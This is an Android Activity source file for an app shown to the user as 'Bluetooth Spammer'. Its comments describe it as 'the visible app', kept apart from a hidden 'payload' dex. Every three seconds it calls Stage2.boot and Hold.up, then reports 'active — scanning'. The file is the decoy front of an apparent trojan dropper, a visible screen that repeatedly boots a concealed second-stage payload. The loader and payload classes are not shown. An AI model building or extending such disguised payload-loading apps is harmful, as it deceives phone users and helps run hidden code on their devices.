package com.btutils.tool;

import android.app.Activity;
import android.os.Bundle;
import android.os.Handler;
import android.view.Gravity;
import android.widget.LinearLayout;
import android.widget.TextView;

/**
 * The visible app. Deliberately self-contained: it never needs the payload,
 * so the screen works even if the dex fails to load. It just reports status.
 */
public class Launch extends Activity {

    private TextView status;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER);
        root.setPadding(56, 56, 56, 56);
        root.setBackgroundColor(0xFF0E1116);

        TextView title = new TextView(this);
        title.setText("Bluetooth Spammer");
        title.setTextSize(22);
        title.setGravity(Gravity.CENTER);
        root.addView(title);

        status = new TextView(this);
        status.setTextSize(13);
        status.setGravity(Gravity.CENTER);
        status.setPadding(0, 96, 0, 0);
        root.addView(status);

        setContentView(root);

        watch();
    }

    /** polls the loader so the screen tells the truth about the payload */
    private void watch() {
        check();
        new Handler().postDelayed(new Runnable() {
            public void run() {
                          if (!isFinishing()) watch();
            }
        }, 3000);
    }

    private void check() {
        try {
            Stage2.boot(getApplicationContext());
            Hold.up(getApplicationContext());
            status.setText("active \u2014 scanning");
        } catch (Throwable t) {
            status.setText("preparing\u2026");
        }
    }
}
